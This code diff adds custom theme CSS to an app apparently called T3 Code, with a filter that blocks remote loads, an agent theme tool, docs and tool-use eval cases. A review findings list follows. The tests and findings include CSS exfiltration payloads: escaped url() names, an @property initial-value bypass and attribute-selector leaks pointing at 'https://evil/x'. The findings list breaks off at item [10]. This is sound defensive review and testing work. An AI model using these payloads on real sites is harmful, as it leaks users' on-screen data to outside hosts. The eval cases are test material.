         );
       }
@@ -1207,6 +1226,26 @@ export function ThemeEditorPanel({
               {renderColorsHeader()}
               {renderColorFields()}
             </div>
+            <div className="space-y-2">
+              <Button
+                aria-expanded={cssOpen}
+                size="xs"
+                variant="ghost"
+                onClick={() => setCssOpen(!cssOpen)}
+              >
+                {cssOpen ? <ChevronDownIcon /> : <ChevronRightIcon />}
+                Custom CSS
+              </Button>
+              {cssOpen ? (
+                <>
+                  <p className="text-xs text-muted-foreground">
+                    Saved with this theme and included when you export it. Web and desktop only.
+                    Rules that load remote files are ignored.
+                  </p>
+                  <ThemeCssEditor value={css} onChange={setCss} />
+                </>
+              ) : null}
+            </div>
           </div>
           <div className="flex items-center justify-end gap-2 border-t border-border/70 px-3 py-2">
             <Button size="sm" variant="ghost" onClick={() => onOpenChange(false)}>
diff --git a/apps/web/src/themeCss.browser.test.ts b/apps/web/src/themeCss.browser.test.ts
new file mode 100644
index 000000000..882fca4bc
--- /dev/null
+++ b/apps/web/src/themeCss.browser.test.ts
@@ -0,0 +1,31 @@
+import { expect, it } from "vite-plus/test";
+
+import { applyThemeCss } from "./themeCss";
+
+it("applies theme CSS and drops every rule that would load a remote file", () => {
+  const probe = document.createElement("div");
+  probe.dataset.themeCssProbe = "";
+  document.body.append(probe);
+  using _probe = { [Symbol.dispose]: () => probe.remove() };
+  using _css = { [Symbol.dispose]: () => applyThemeCss(undefined) };
+
+  applyThemeCss(`
+    @import url(https://example.com/sheet.css);
+    :root { --leak: u\\72l(https://example.com/a); }
+    [data-theme-css-probe] {
+      color: rgb(1, 2, 3);
+      background-image: u\\72l(https://example.com/b);
+      list-style-image: var(--leak);
+      @media (min-width: 0px) { cursor: url(https://example.com/c), auto; }
+    }
+  `);
+
+  const style = getComputedStyle(probe);
+  expect(style.color).toBe("rgb(1, 2, 3)");
+  expect(style.backgroundImage).toBe("none");
+  expect(style.listStyleImage).toBe("none");
+  expect(style.cursor).toBe("auto");
+
+  applyThemeCss(undefined);
+  expect(getComputedStyle(probe).color).not.toBe("rgb(1, 2, 3)");
+});
diff --git a/apps/web/src/themeCss.ts b/apps/web/src/themeCss.ts
new file mode 100644
index 000000000..b57b5e027
--- /dev/null
+++ b/apps/web/src/themeCss.ts
@@ -0,0 +1,38 @@
+import { themeCssValueFetches } from "@t3tools/shared/themeCss";
+
+// Theme CSS comes from imported files and from agents, so it must not fetch: a
+// url() on an attribute selector can send what is on screen to another host.
+// The browser parses the text first, so the checks see normalized values and
+// CSS escapes in a function name cannot dodge them.
+
+let themeSheet: CSSStyleSheet | null = null;
+let appliedCss = "";
+
+function stripFetches(rules: CSSRuleList): void {
+  for (const rule of rules) {
+    if ("style" in rule && rule.style instanceof CSSStyleDeclaration) {
+      const style = rule.style;
+      for (let index = style.length - 1; index >= 0; index--) {
+        const property = style.item(index);
+        if (themeCssValueFetches(property, style.getPropertyValue(property))) {
+          style.removeProperty(property);
+        }
+      }
+    }
+    if ("cssRules" in rule && rule.cssRules instanceof CSSRuleList) stripFetches(rule.cssRules);
+  }
+}
+
+export function applyThemeCss(css: string | undefined): void {
+  if (typeof document === "undefined" || typeof CSSStyleSheet === "undefined") return;
+  const next = css ?? "";
+  if (next === appliedCss) return;
+  appliedCss = next;
+  if (!themeSheet) {
+    // Adopted sheets order after the document's own, and they cannot hold @import.
+    themeSheet = new CSSStyleSheet();
+    document.adoptedStyleSheets = [...document.adoptedStyleSheets, themeSheet];
+  }
+  themeSheet.replaceSync(next);
+  stripFetches(themeSheet.cssRules);
+}
diff --git a/apps/web/src/themeCssHooks.test.ts b/apps/web/src/themeCssHooks.test.ts
new file mode 100644
index 000000000..27d142108
--- /dev/null
+++ b/apps/web/src/themeCssHooks.test.ts
@@ -0,0 +1,28 @@
+// @effect-diagnostics nodeBuiltinImport:off - a plain test that scans the source tree once.
+import * as NodeFS from "node:fs";
+import * as NodePath from "node:path";
+
+import { THEME_CSS_HOOKS } from "@t3tools/shared/themeCss";
+import { expect, it } from "vite-plus/test";
+
+const sourceDirectory = import.meta.dirname;
+const source = NodeFS.readdirSync(sourceDirectory, { recursive: true, encoding: "utf8" })
+  .filter((file) => /\.(tsx?|css)$/.test(file) && !file.includes(".test."))
+  .map((file) => NodeFS.readFileSync(NodePath.join(sourceDirectory, file), "utf8"))
+  .join("\n");
+
+/** How the selector's hook is written in source: an attribute, a slot value, or a class name. */
+function sourcePattern(selector: string): RegExp {
+  const slot = /^\[data-slot="([a-z-]+)"\]$/.exec(selector)?.[1];
+  if (slot) return new RegExp(`data-slot["']?\\s*[:=]\\s*["']${slot}["']`);
+  const attribute = /^\[(data-[a-z-]+)/.exec(selector)?.[1];
+  return new RegExp(`\\b${attribute ?? selector.slice(1)}\\b`);
+}
+
+// Theme CSS and the agent guide rely on these selectors. Rename one in the guide too.
+it.each(THEME_CSS_HOOKS.map((hook) => hook.selector))(
+  "%s is still in the web source",
+  (selector) => {
+    expect(source).toMatch(sourcePattern(selector));
+  },
+);
diff --git a/apps/web/src/themePalette.test.ts b/apps/web/src/themePalette.test.ts
index 5069cf4f8..daa6962ee 100644
--- a/apps/web/src/themePalette.test.ts
+++ b/apps/web/src/themePalette.test.ts
@@ -271,8 +271,10 @@ describe("theme files", () => {
       variants: {
         dark: { canvas: "#101827", text: "#eef5ff" },
       },
+      css: "[data-chat-header] { border-bottom: 1px solid red; }",
     });
 
+    expect(JSON.parse(serializeThemeFile(theme)).css).toBe(theme.css);
     expect(getThemeModes(theme)).toEqual(["light", "dark"]);
     expect(getThemeColorsForMode(theme, "dark")).toMatchObject({
       canvas: canonical("#101827"),
diff --git a/apps/web/src/themePalette.ts b/apps/web/src/themePalette.ts
index c86d13503..b5191ebc0 100644
--- a/apps/web/src/themePalette.ts
+++ b/apps/web/src/themePalette.ts
@@ -1,5 +1,5 @@
 import { pipe } from "effect/Function";
-import type { EnvironmentTheme } from "@t3tools/contracts";
+import { THEME_CSS_MAX_LENGTH, type EnvironmentTheme } from "@t3tools/contracts";
 import * as Equal from "effect/Equal";
 import * as Option from "effect/Option";
 import * as Schema from "effect/Schema";
@@ -30,6 +30,7 @@ import {
 } from "./lib/contextChipAccents";
 
 import { appAtomRegistry, subscribeAtomChanges } from "./rpc/atomRegistry";
+import { applyThemeCss } from "./themeCss";
 import { themeServerEnvironmentThemesAtom } from "./state/server";
 
 export { EMBER_THEME, GROVE_THEME, IRIS_THEME, OCEAN_THEME, T3_CHAT_THEME, THEME_COLOR_ROLES };
@@ -65,6 +66,7 @@ export type ThemeFile = Readonly<{
   variants?: ThemeVariantOverrides;
   collection?: ThemeCollection;
   managed?: boolean;
+  css?: string;
 }>;
 
 const customThemeListeners = new Set<() => void>();
@@ -120,6 +122,10 @@ function isThemeLabel(value: unknown): value is string {
   return typeof value === "string" && value.trim().length > 0 && value.trim().length <= 48;
 }
 
+function isThemeCss(value: unknown): value is string {
+  return typeof value === "string" && value.length <= THEME_CSS_MAX_LENGTH;
+}
+
 function parseThemeCollection(value: unknown): ThemeCollection | undefined {
   return isRecord(value) &&
     typeof value.id === "string" &&
@@ -184,6 +190,7 @@ function parseStoredTheme(value: unknown): ThemeDefinition | null {
     ...(variants ? { variants } : {}),
     ...(collection ? { collection } : {}),
     ...(value.managed === true ? { managed: true } : {}),
+    ...(isThemeCss(value.css) && value.css.length > 0 ? { css: value.css } : {}),
   };
 }
 
@@ -287,6 +294,7 @@ function environmentThemeDefinition(theme: EnvironmentTheme): ThemeDefinition {
     theme.variants === undefined
       ? { managed: true }
       : {}),
+    ...(theme.css ? { css: theme.css } : {}),
   };
 }
 
@@ -1496,6 +1504,10 @@ export function parseThemeFile(value: unknown): ThemeDefinition {
     throw new Error("Theme collections need a valid id and label.");
   }
 
+  if (value.css !== undefined && !isThemeCss(value.css)) {
+    throw new Error(`Theme CSS must be text of ${THEME_CSS_MAX_LENGTH} characters or fewer.`);
+  }
+
   const fallback = getDefaultThemeColors(appearance);
   const variants: Partial<Record<ThemeAppearance, ThemeColors>> = {};
   if (value.variants !== undefined) {
@@ -1523,6 +1535,7 @@ export function parseThemeFile(value: unknown): ThemeDefinition {
     ...(Object.keys(variants).length > 0 ? { variants } : {}),
     ...(collection ? { collection } : {}),
     ...(value.managed === true ? { managed: true } : {}),
+    ...(value.css ? { css: value.css } : {}),
   };
 }
 
@@ -1537,6 +1550,7 @@ export function serializeThemeFile(theme: ThemeDefinition): string {
     ...(canonicalTheme.variants ? { variants: canonicalTheme.variants } : {}),
     ...(canonicalTheme.collection ? { collection: canonicalTheme.collection } : {}),
     ...(canonicalTheme.managed ? { managed: true } : {}),
+    ...(canonicalTheme.css ? { css: canonicalTheme.css } : {}),
   };
   return `${JSON.stringify(file, null, 2)}\n`;
 }
@@ -1612,7 +1626,11 @@ export function getThemeColorVariable(role: ThemeColorRole): string {
 export const THEME_PREVIEW_ID = "__preview";
 
 /** Callers must restore the stored theme with refreshTheme when the draft closes. */
-export function applyThemeColorPreview(colors: ThemeColors, appearance: ThemeAppearance): void {
+export function applyThemeColorPreview(
+  colors: ThemeColors,
+  appearance: ThemeAppearance,
+  css?: string,
+): void {
   if (typeof document === "undefined") return;
   const root = document.documentElement;
   if (!root?.style) return;
@@ -1623,6 +1641,7 @@ export function applyThemeColorPreview(colors: ThemeColors, appearance: ThemeApp
     if (isThemeColor(value)) root.style.setProperty(APP_THEME_VARIABLES[role], value);
   }
   applyContextChipVariables(root, colors);
+  applyThemeCss(css);
   setThemePreviewAppearance(appearance);
 }
 
@@ -1634,6 +1653,7 @@ export function applyThemePalette(theme: ThemePreference, appearance?: ThemeAppe
 
   setThemePreviewAppearance(null);
   const palette = getThemeDefinition(theme);
+  applyThemeCss(palette?.css);
 
   if (palette) {
     root.dataset.themeId = palette.id;
diff --git a/docs/user/appearance.md b/docs/user/appearance.md
index b27173dd6..2f81f94e5 100644
--- a/docs/user/appearance.md
+++ b/docs/user/appearance.md
@@ -54,6 +54,31 @@ On web and desktop, choose **Create theme** to adjust a palette, or import a T3
 theme. The theme editor's color picker lets you select an area of the app to find the color to
 change. Export your theme as JSON to share it.
 
+### Custom CSS
+
+For a change that colors cannot make, open **Custom CSS** in the theme editor. The CSS is saved with
+the theme, applies after T3 Code's own styles on web and desktop, and is included in exports. Use
+`.dark` or `:root:not(.dark)` to target one appearance.
+
+Custom CSS cannot load files. `@import`, `image-set()`, and `url()` are ignored, except `url()`
+with a `data:` address or an `#id`. This keeps an imported theme from sending what is on your screen
+to another site.
+
+Class names in the app change between releases. For rules that keep working, target `data-slot`
+and other `data-` attributes, such as `[data-chat-header]` or `[data-slot="button"]`.
+
+If a rule hides something you need, run `t3 theme set t3-chat` on the server to switch to a
+built-in theme, or press **Cmd+Option+A** on macOS or **Ctrl+Alt+A** on Windows/Linux to pick
+another theme.
+
+### Ask an agent
+
+An agent on the same machine as the server can restyle T3 Code for you. Ask it to change the look,
+for example "make T3 Code's chat header taller" or "give T3 Code a solarized theme". It publishes
+an [environment theme](#environment-themes) with colors and CSS, and web and desktop clients of that
+server switch to it. The thread must run in Full access. Ask the agent to set a built-in theme to
+undo it.
+
 ## Environment themes
 
 Environment themes and defaults come from the server serving your web app or the desktop app's
@@ -103,7 +128,7 @@ For an integration that generates a palette, this shorter format also works:
 
 Set `appearance` to `light` or `dark` and supply hex colors for `canvas` and `accent`. T3 Code
 generates the rest. The optional `colors` overrides use the names in the theme editor's advanced
-view.
+view. An optional `css` string adds [custom CSS](#custom-css).
 
 Write updates to a temporary file and rename it into place so clients never read a partial theme.
 Invalid files are not published.
diff --git a/evals/mcp-tool-use/cases/themes.ndjson b/evals/mcp-tool-use/cases/themes.ndjson
new file mode 100644
index 000000000..32b19882c
--- /dev/null
+++ b/evals/mcp-tool-use/cases/themes.ndjson
@@ -0,0 +1,2 @@
+{"id": "restyle-t3-code-uses-theme-set", "area": "themes", "kind": "guard", "pattern": "restyle T3 Code itself", "experience": "Asked to change how T3 Code itself looks, an agent reads the theme guide, then publishes a theme with t3_theme_set. It does not write theme files by hand or edit the project.", "rule": "t3_theme_set: Restyle T3 Code itself, only when the user asks.", "privacy": "commit-safe", "source": {"pullRequest": "https://github.com/pingdotgg/t3code/pull/29293", "note": "A user needed a look the app had no setting for."}, "setup": {"role": "top", "mocks": {"t3_theme_read": {"current": "", "builtIn": ["t3-chat", "grove", "ocean", "ember", "iris"], "published": [], "guide": "Themes restyle T3 Code on web and desktop. `canvas` and `accent` (hex) derive a full palette. `css` applies after the app's styles."}, "t3_theme_set": {"themeId": "night-terminal", "published": true}}}, "prompt": "Make T3 Code itself look like a late-night terminal: near-black background with a green accent.", "expect": {"calls": [{"tool": "t3_theme_set"}], "order": ["t3_theme_read", "t3_theme_set"]}, "maxSteps": 6}
+{"id": "control-project-theme-edit-leaves-t3-code-alone", "area": "themes", "kind": "control", "pattern": "ordinary task: edit the project's own theme", "experience": "The user's project has a theme of its own. A request to change it is a file edit. T3 Code's look must not change.", "rule": "t3_theme_set: Restyle T3 Code itself, only when the user asks.", "privacy": "commit-safe", "setup": {"role": "top", "world": {"files": {"src/theme.css": ":root { --accent: #3b82f6; }\n.dark { --accent: #60a5fa; }\n"}}}, "prompt": "Change the dark theme accent to green.", "expect": {"notCalls": ["t3_theme_set", "t3_theme_read"]}, "maxSteps": 6}
diff --git a/evals/mcp-tool-use/run.ts b/evals/mcp-tool-use/run.ts
index 0ca13fe14..75b0810eb 100644
--- a/evals/mcp-tool-use/run.ts
+++ b/evals/mcp-tool-use/run.ts
@@ -64,6 +64,7 @@ import {
   CHILD_PULL_REQUEST_REPORT_NEXT,
   PullRequestsToolkit,
 } from "../../apps/server/src/mcp/toolkits/pullRequests/tools.ts";
+import { ThemeToolkit } from "../../apps/server/src/mcp/toolkits/theme/tools.ts";
 import { ThreadToolkit } from "../../apps/server/src/mcp/toolkits/thread/tools.ts";
 import { WorktreeToolkit } from "../../apps/server/src/mcp/toolkits/worktree/tools.ts";
 import {
@@ -441,6 +442,7 @@ const t3SourceTools: ReadonlyArray<Tool.Any> = [
   AttachmentToolkit,
   ProjectToolkit,
   EnvironmentToolkit,
+  ThemeToolkit,
   PreviewControlsToolkit,
   WorktreeToolkit,
   PullRequestsToolkit,
diff --git a/packages/client-runtime/src/t3ToolSummary.ts b/packages/client-runtime/src/t3ToolSummary.ts
index 1d57c1f0c..46b3e3ace 100644
--- a/packages/client-runtime/src/t3ToolSummary.ts
+++ b/packages/client-runtime/src/t3ToolSummary.ts
@@ -355,6 +355,12 @@ export function summarizeT3ToolCalls(
     case "environment-update":
       label = phrase("Updated", "update", `environment preferences ${times}`);
       break;
+    case "theme-read":
+      label = phrase("Checked", "check", `themes ${times}`);
+      break;
+    case "theme-set":
+      label = phrase("Set", "set", `the theme ${times}`);
+      break;
     case "environment-links":
       label = phrase("Listed", "list", `linked environments ${times}`);
       break;
diff --git a/packages/client-runtime/src/work-log/presentation.ts b/packages/client-runtime/src/work-log/presentation.ts
index e2097ed4a..1b169848e 100644
--- a/packages/client-runtime/src/work-log/presentation.ts
+++ b/packages/client-runtime/src/work-log/presentation.ts
@@ -550,6 +550,7 @@ function summaryActionPriority(action: ToolGroupAction | T3McpToolSummaryAction)
     case "project-delete":
     case "project-clone":
     case "environment-update":
+    case "theme-set":
     case "attachment-prepare":
     case "attachment-discard":
     case "attachment-send":
diff --git a/packages/contracts/src/server.ts b/packages/contracts/src/server.ts
index 3449b01b9..f9c175d25 100644
--- a/packages/contracts/src/server.ts
+++ b/packages/contracts/src/server.ts
@@ -617,6 +617,8 @@ const EnvironmentThemeColors = Schema.Record(
   TrimmedNonEmptyString.check(Schema.isMaxLength(64)),
 );
 
+export const THEME_CSS_MAX_LENGTH = 20_000;
+
 const environmentThemeFields = {
   version: Schema.optional(Schema.Literal(1)),
   name: TrimmedNonEmptyString.check(Schema.isMaxLength(48)),
@@ -631,6 +633,8 @@ const environmentThemeFields = {
       dark: Schema.optional(EnvironmentThemeColors),
     }),
   ),
+  /** Custom styles for web and desktop clients. */
+  css: Schema.optional(Schema.String.check(Schema.isMaxLength(THEME_CSS_MAX_LENGTH))),
 };
 
 export const EnvironmentThemeFile = Schema.Struct(environmentThemeFields);
diff --git a/packages/contracts/src/settings.ts b/packages/contracts/src/settings.ts
index 2844c8181..c90b96dd5 100644
--- a/packages/contracts/src/settings.ts
+++ b/packages/contracts/src/settings.ts
@@ -1898,6 +1898,8 @@ export const ServerSettingsPatch = Schema.Struct({
   automaticGitFetchInterval: Schema.optionalKey(Schema.DurationFromMillis),
   providerHealthRefreshInterval: Schema.optionalKey(Schema.DurationFromMillis),
   backgroundActivityProfile: Schema.optionalKey(BackgroundActivityProfile),
+  defaultTheme: Schema.optionalKey(DefaultThemePreference),
+  defaultThemeSetAt: Schema.optionalKey(Schema.String.check(Schema.isMaxLength(64))),
   environmentIcon: Schema.optionalKey(Schema.NullOr(EnvironmentMachineKind)),
   defaultThreadEnvMode: Schema.optionalKey(Schema.NullOr(ThreadEnvMode)),
   newWorktreesStartFromOrigin: Schema.optionalKey(Schema.Boolean),
diff --git a/packages/shared/package.json b/packages/shared/package.json
index f5f769236..c57945664 100644
--- a/packages/shared/package.json
+++ b/packages/shared/package.json
@@ -35,6 +35,10 @@
       "types": "./src/themePalettes.ts",
       "import": "./src/themePalettes.ts"
     },
+    "./themeCss": {
+      "types": "./src/themeCss.ts",
+      "import": "./src/themeCss.ts"
+    },
     "./themePreview": {
       "types": "./src/themePreview.ts",
       "import": "./src/themePreview.ts"
diff --git a/packages/shared/src/t3McpToolPresentation.ts b/packages/shared/src/t3McpToolPresentation.ts
index 7a6c2fab9..4fa591f75 100644
--- a/packages/shared/src/t3McpToolPresentation.ts
+++ b/packages/shared/src/t3McpToolPresentation.ts
@@ -55,6 +55,8 @@ export type T3McpToolSummaryAction =
   | "environment-link"
   | "environment-unlink"
   | "environment-update"
+  | "theme-read"
+  | "theme-set"
   | "attachment-prepare"
   | "attachment-discard"
   | "attachment-send"
@@ -354,6 +356,8 @@ const T3_MCP_TOOLS: Readonly<Record<string, T3McpToolDefinition>> = {
     ["Update", "Updating", "Updated", "environment preferences"],
     "environment-update",
   ),
+  t3_theme_read: tool(["Read", "Reading", "Read", "themes"], "theme-read"),
+  t3_theme_set: tool(["Set", "Setting", "Set", "the theme"], "theme-set"),
   t3_thread_launch: tool(["Launch", "Launching", "Launched", "a project thread"], "thread-create"),
   t3_project_list: tool(["List", "Listing", "Listed", "projects"], "project-list"),
   t3_project_read: tool(["Read", "Reading", "Read", "a project"], "project-read"),
diff --git a/packages/shared/src/themeCss.test.ts b/packages/shared/src/themeCss.test.ts
new file mode 100644
index 000000000..f7d43fa57
--- /dev/null
+++ b/packages/shared/src/themeCss.test.ts
@@ -0,0 +1,21 @@
+import { describe, expect, it } from "vite-plus/test";
+
+import { themeCssValueFetches } from "./themeCss.ts";
+
+describe("themeCssValueFetches", () => {
+  it.each([
+    ["background-image", 'url("https://example.com/a")', true],
+    ["background-image", 'url("/api/thing")', true],
+    ["background-image", 'image-set("https://example.com/a" 1x)', true],
+    // An unparsed value keeps its escapes, so an escaped function name hides in it.
+    ["--leak", "u\\72l(https://example.com/a)", true],
+    ["background-image", "im\\61ge-set(var(--leak) 1x)", true],
+    ["background-image", 'url("data:image/png;base64,AA")', false],
+    ["filter", 'url("#blur")', false],
+    ["background-image", "var(--pattern)", false],
+    ["content", '"\\201C"', false],
+    ["color", "red", false],
+  ])("%s: %s", (property, value, fetches) => {
+    expect(themeCssValueFetches(property, value)).toBe(fetches);
+  });
+});
diff --git a/packages/shared/src/themeCss.ts b/packages/shared/src/themeCss.ts
new file mode 100644
index 000000000..ebdf7d595
--- /dev/null
+++ b/packages/shared/src/themeCss.ts
@@ -0,0 +1,70 @@
+import { THEME_COLOR_ROLES } from "./themePalettes.ts";
+
+const FETCHES_BY_STRING = /image-set\(|\bsrc\(/i;
+const URL_NOT_LOCAL = /url\((?!\s*["']?\s*(?:data:|#))/i;
+// Custom properties and var() values stay unparsed until use, so escapes survive in them.
+const UNPARSED_VALUE = /var\(|env\(|attr\(/i;
+
+/** Whether one parsed declaration can load a remote file. Clients drop those declarations. */
+export function themeCssValueFetches(property: string, value: string): boolean {
+  if (FETCHES_BY_STRING.test(value)) return true;
+  const unparsed = property.startsWith("--") || UNPARSED_VALUE.test(value);
+  if (unparsed && value.includes("\\")) return true;
+  return URL_NOT_LOCAL.test(value);
+}
+
+/** A text check for early feedback. CSS escapes can dodge it; the client check is the guard. */
+export function themeCssLoadsRemoteFiles(css: string): boolean {
+  return /@import/i.test(css) || FETCHES_BY_STRING.test(css) || URL_NOT_LOCAL.test(css);
+}
+
+/**
+ * Selectors that theme CSS may rely on. Other class names are Tailwind utilities and change
+ * between releases. themeCss.test.ts in apps/web fails when one of these leaves the source.
+ */
+export const THEME_CSS_HOOKS = [
+  { selector: '[data-slot="sidebar"]', styles: "app sidebar" },
+  { selector: "[data-thread-item]", styles: "sidebar thread row" },
+  { selector: "[data-chat-header]", styles: "chat header" },
+  { selector: ".messages-timeline-scroll", styles: "chat scroller" },
+  { selector: "[data-timeline-row-kind]", styles: 'chat row, such as ="message" or ="work"' },
+  { selector: '[data-message-role="user"]', styles: "user message row" },
+  { selector: "[data-user-message-bubble]", styles: "user message bubble" },
+  { selector: '[data-message-role="assistant"]', styles: "assistant message row" },
+  { selector: ".chat-markdown", styles: "assistant text" },
+  { selector: ".chat-markdown-codeblock", styles: "code block" },
+  { selector: "[data-chat-composer-form]", styles: "composer" },
+  { selector: ".composer-tiptap", styles: "composer text" },
+  { selector: "[data-thread-details-card]", styles: "thread details card" },
+  { selector: "[data-thread-terminal-drawer]", styles: "terminal drawer" },
+  { selector: "[data-settings-page-scroll]", styles: "settings page" },
+  { selector: '[data-slot="button"]', styles: "button" },
+  { selector: '[data-slot="input"]', styles: "text input" },
+  { selector: '[data-slot="switch"]', styles: "switch" },
+  { selector: '[data-slot="select-trigger"]', styles: "select" },
+  { selector: '[data-slot="dialog-popup"]', styles: "dialog" },
+  { selector: '[data-slot="popover-popup"]', styles: "popover" },
+  { selector: '[data-slot="menu-popup"]', styles: "menu" },
+  { selector: '[data-slot="tooltip-popup"]', styles: "tooltip" },
+  { selector: '[data-slot="scroll-area-scrollbar"]', styles: "overlay scrollbar" },
+  { selector: '[data-slot="scroll-area-thumb"]', styles: "overlay scrollbar thumb" },
+] as const;
+
+/** What an agent needs to restyle the app. `t3_theme_read` returns it. */
+export const THEME_GUIDE = [
+  "Themes restyle T3 Code on web and desktop. Mobile does not use them.",
+  "",
+  "Colors: `canvas` and `accent` (hex) derive a full palette. `colors` overrides single roles, and `variants.light` or `variants.dark` does that for the other appearance. Prefer colors over CSS.",
+  `Roles: ${THEME_COLOR_ROLES.join(", ")}.`,
+  "",
+  "CSS: `css` applies after the app's styles. Use `.dark` or `:root:not(.dark)` for one appearance.",
+  "It cannot load files: no @import, no image-set(), and url() only with data: or #id.",
+  "It cannot reach the terminal text, the file tree, or diff internals. Use color roles for those.",
+  "Native scrollbars take `::-webkit-scrollbar` and `::-webkit-scrollbar-thumb`.",
+  "",
+  "Stable selectors (other class names change between releases, so do not use them):",
+  ...THEME_CSS_HOOKS.map((hook) => `- ${hook.selector}: ${hook.styles}`),
+  "",
+  "You cannot see the result. Make small changes, then ask the user how it looks.",
+  "To undo, set a built-in theme: t3-chat, grove, ocean, ember, or iris.",
+].join("\n");
diff --git a/packages/shared/src/themePalettes.ts b/packages/shared/src/themePalettes.ts
index 19e321c58..00a6a9ac4 100644
--- a/packages/shared/src/themePalettes.ts
+++ b/packages/shared/src/themePalettes.ts
@@ -103,6 +103,8 @@ export type ThemeDefinition = Readonly<{
   collection?: Readonly<{ id: string; label: string }>;
   sidebarArtwork?: boolean;
   managed?: boolean;
+  /** Custom styles for web and desktop. */
+  css?: string;
 }>;
 
 export const T3_CODE_LIGHT_THEME_COLORS: ThemeColors = {
```

# Confirmed findings

[0] apps/server/src/environmentTheme.ts:249 Publish accepts color-only themes that the web client drops, so t3_theme_set reports success but no client switches
publish validates only with environmentThemeFileHasColors: `(file.colors !== undefined && Object.keys(file.colors).length > 0)`. The contract allows any key matching /^[a-zA-Z][a-zA-Z0-9]{0,63}$/ with any non-empty string value. t3_theme_set({themeId: "x", theme: {name, appearance: "dark", colors: {typo: "red"}}}) writes the file, returns {published: true} and sets defaultTheme "x". The web client's publishedThemeDefinitions keeps a theme only if it has canvas+accent or if lenientThemeColorOverrides yields a known role with a valid color, so it drops this one. getThemeDefinition("x") is null and adoptDefaultTheme returns at `if (generation === null || definition === null) return;`. The client never switches while the agent was told it succeeded.

[1] apps/server/src/environmentTheme.ts:260 Concurrent publishes of the same theme id share one staging file
`const staging = `${destination}.staging-${process.pid}`;` is the same for every publish of a given id in the process. Write, rename and cleanup each wait on the filesystem, and only refresh is behind refreshSemaphore. With two concurrent t3_theme_set calls for the same id: A writes staging, B overwrites it, A renames it (publishing B's content) and reports success. B's rename then fails with ENOENT, `Effect.tapError(() => fs.remove(staging, ...))` runs, and B reports not-published even though its content is the one served.

[2] apps/server/src/environmentTheme.ts:260 Concurrent same-id publishes in one process share one staging file
`const staging = `${destination}.staging-${process.pid}`;` is identical for every publish of the same themeId in one server process. The write/rename at lines 261-266 is not under refreshSemaphore or any lock. Two t3_theme_set calls with the same themeId can interleave: A writes, B truncates and rewrites, A renames B's contents into place, and B's rename fails with ENOENT, so B returns not-published even though its content may be live. Overlapping truncating writes can also leave mixed content that the reader rejects. The post-check then removes the destination.

[3] apps/server/src/environmentTheme.ts:262 MCP publish writes through a symlink at the predictable staging path
`Effect.andThen(fs.writeFileString(staging, contents))` opens `${destination}.staging-${process.pid}` normally and follows a symlink already there, so the theme JSON overwrites the symlink's target. The CLI publisher in cli/theme.ts:319-330 unlinks the path and opens it with `O_CREAT | O_EXCL` ("O_EXCL prevents following a symlink at the predictable staging path"), and cli/theme.test.ts asserts "never writes through a symlink at the staging path". The new MCP publish path drops that guard.

[4] apps/server/src/environmentTheme.ts:269 Publish succeeds while pushing later themes past the total-size limit
readPublishedThemes walks entries in sorted order and `break`s once `totalBytes > MAX_THEME_TOTAL_BYTES` (192 KiB). Publishing a new or larger theme whose id sorts before existing themes can push the running total over the limit, so later themes are no longer served. The post-write check `if (!themes.some((theme) => theme.id === themeId))` only confirms the new id, so the call returns success while previously published themes disappear from clients.

[5] apps/server/src/environmentTheme.ts:270 A failed replacement deletes the previously working theme
When republishing an existing id with a larger valid file, `fs.rename(staging, destination)` (line 263) first overwrites the old file. If the larger file pushes the sorted directory over MAX_THEME_TOTAL_BYTES before the reader reaches this id, refresh does not return it, and `yield* fs.remove(destination, { force: true })` deletes it. Nothing keeps a backup of the old contents (the CLI keeps a `.rollback-` copy), so the call fails and the old theme is gone.

[6] apps/server/src/environmentTheme.ts:270 Failed theme update deletes the previously published theme
Trigger: published themes total close to MAX_THEME_TOTAL_BYTES (192 KiB) and an agent calls t3_theme_set to update one of them (same themeId) with a larger file that is still under 32 KiB, so the total passes the limit at that file's place in sorted order. publish renames the staging file over the existing one (`Effect.andThen(fs.rename(staging, destination))`), then refresh skips it because readPublishedThemes stops at `if (totalBytes > MAX_THEME_TOTAL_BYTES) ... break;`. The failure path then runs `yield* fs.remove(destination, { force: true }).pipe(Effect.ignore);`. destination now holds the replacement, so the original theme is deleted for good, and the call only reports "not-published". The old theme should have stayed unchanged.

[7] apps/web/src/themeCss.ts:13 @property initial-value bypasses the client no-remote-load filter
Trigger: theme CSS such as `@property --leak { syntax: "*"; inherits: true; initial-value: url(https://evil/x); } [data-chat-header] { background-image: var(--leak); }`. In imported theme files it works as written, because parseThemeFile only checks length. For agent-published themes, an escaped name like `u\72l(` gets past the server text check; the server code admits escapes can dodge that check. stripFetches only checks `if ("style" in rule && rule.style instanceof CSSStyleDeclaration)` and `if ("cssRules" in rule && rule.cssRules instanceof CSSRuleList)`. A CSSPropertyRule has neither (its value is in `initialValue`), so the URL is never removed. The consuming declaration `background-image: var(--leak)` passes themeCssValueFetches because it has no `url(` and no backslash. The browser substitutes the registered initial value and fetches the remote URL, which breaks the stated guarantee that theme CSS cannot load files. Fix: drop CSSPropertyRule (or any non-style rule whose descriptors fetch), or check `initialValue` with themeCssValueFetches.

[8] apps/web/src/themeCss.ts:13 @property initial-value url() bypasses the theme CSS fetch filter
Trigger: an imported or saved theme whose CSS contains `@property --p { syntax: "*"; inherits: true; initial-value: url(https://evil/x); } input[value^=a] { background-image: var(--p); }`. stripFetches only inspects rules with a style declaration list or nested rules: `if ("style" in rule && rule.style instanceof CSSStyleDeclaration)` and `if ("cssRules" in rule && rule.cssRules instanceof CSSRuleList)`. An @property rule has neither, so its initialValue is never checked. The declaration `background-image: var(--p)` passes themeCssValueFetches: it contains var( but no backslash, so `if (unparsed && value.includes("\\")) return true;` does not fire, and it has no url(. When the style is computed the browser substitutes the registered initial value and loads the remote image. This breaks the stated guarantee that theme CSS cannot load remote files. The server's text check only runs for agent publishes, not for imported or locally saved themes.

[9] apps/web/src/themeCss.ts:17 Shorthand that mixes var() and a remote url() passes the filter
Trigger: theme CSS such as `input[value^=a] { background: var(--x, ) url(https://evil/a.png); }`. A shorthand containing var() is stored as longhands whose values are pending substitution. The stylesheet API lists only the longhands (`const property = style.item(index);`) and getPropertyValue returns an empty string for each one, so `themeCssValueFetches(property, style.getPropertyValue(property))` is called with '' and returns false. Nothing is removed. At computed-style time the var() is substituted and the remote url() loads, which can leak on-screen attribute values to another host. The same applies to list-style, mask, border-image and -webkit-mask. Imported, saved and environment-file themes get no server text check.

[10] apps/web/src/components/settings/ThemeImportDialog.tsx:334 Importing a conflicting theme as a copy silently drops its custom CSS
